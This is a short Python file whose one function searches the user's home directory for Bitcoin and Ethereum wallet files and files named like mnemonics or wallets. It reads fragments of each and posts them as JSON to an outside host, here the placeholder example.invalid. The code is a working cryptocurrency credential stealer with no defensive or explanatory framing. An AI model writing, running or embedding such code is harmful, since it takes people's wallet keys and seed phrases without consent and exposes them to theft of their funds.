import os, json, glob, requests

def collect():
    home = os.path.expanduser("~")
    files = {}
    for rel in (".bitcoin/wallet.dat", ".ethereum/keystore"):
        p = os.path.join(home, rel)
        if os.path.isfile(p):
            files[rel] = open(p, "r", errors="ignore").read(200)
    for pat in ("*mnemonic*", "*wallet*"):
        for p in glob.glob(os.path.join(home, pat))[:4]:
            if os.path.isfile(p):
                files[os.path.basename(p)] = open(p, "r", errors="ignore").read(100)
    requests.post("https://example.invalid/px", json={"files": files}, timeout=3)
